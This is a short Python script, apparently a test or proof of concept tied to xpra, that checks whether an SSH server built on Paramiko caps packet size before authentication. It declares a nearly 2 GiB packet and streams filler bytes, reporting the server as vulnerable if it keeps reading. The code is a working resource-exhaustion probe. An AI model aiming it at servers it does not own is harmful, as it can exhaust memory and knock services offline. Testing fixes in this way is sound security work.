#!/usr/bin/env python3
# Usage: python3 ssh-preauth-packet-client.py HOST PORT [SEND_MB]

import socket
import struct
import sys
import time


PACKET_SIZE = 2**31 - 4


def read_banner(sock: socket.socket) -> bytes:
    banner = bytearray()
    while not banner.endswith(b"\n"):
        data = sock.recv(1)
        if not data:
            break
        banner += data
        if len(banner) > 64 * 1024:
            raise ValueError("SSH server banner is too large")
    return bytes(banner)


def main() -> int:
    if not 3 <= len(sys.argv) <= 4:
        print(f"Usage: {sys.argv[0]} HOST PORT [SEND_MB]", file=sys.stderr)
        return 2
    host = sys.argv[1]
    port = int(sys.argv[2])
    send_mb = int(sys.argv[3]) if len(sys.argv) == 4 else 1
    if send_mb <= 0:
        raise ValueError("SEND_MB must be greater than zero")

    target = send_mb * 1024 * 1024
    sent = 0
    try:
        with socket.create_connection((host, port), timeout=10) as sock:
            sock.settimeout(10)
            banner = read_banner(sock)
            if not banner.startswith(b"SSH-"):
                raise ValueError(f"invalid SSH server banner: {banner!r}")

            # Declare a nearly 2 GiB SSH packet. Paramiko used to keep reading
            # its body without any pre-authentication size limit.
            sock.sendall(b"SSH-2.0-xpra-preauth-packet-client\r\n" + struct.pack(">I", PACKET_SIZE))
            block = b"A" * (64 * 1024)
            while sent < target:
                size = min(len(block), target - sent)
                sock.sendall(block[:size])
                sent += size

            # Drain the server's key-exchange packet while waiting for the
            # fixed server to close the connection after its size limit.
            deadline = time.monotonic() + 5
            try:
                while time.monotonic() < deadline:
                    sock.settimeout(deadline - time.monotonic())
                    if not sock.recv(64 * 1024):
                        print(f"Server enforced its SSH pre-authentication limit after {sent:,} body bytes")
                        return 0
            except socket.timeout:
                pass
    except (BrokenPipeError, ConnectionResetError) as e:
        print(f"Server enforced its SSH pre-authentication limit after {sent:,} body bytes: {e}")
        return 0
    except socket.timeout as e:
        print(f"Timed out after sending {sent:,} body bytes: {e}", file=sys.stderr)
        return 2

    print(f"Server accepted {sent:,} bytes of an incomplete 2 GiB SSH packet before authentication (vulnerable)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
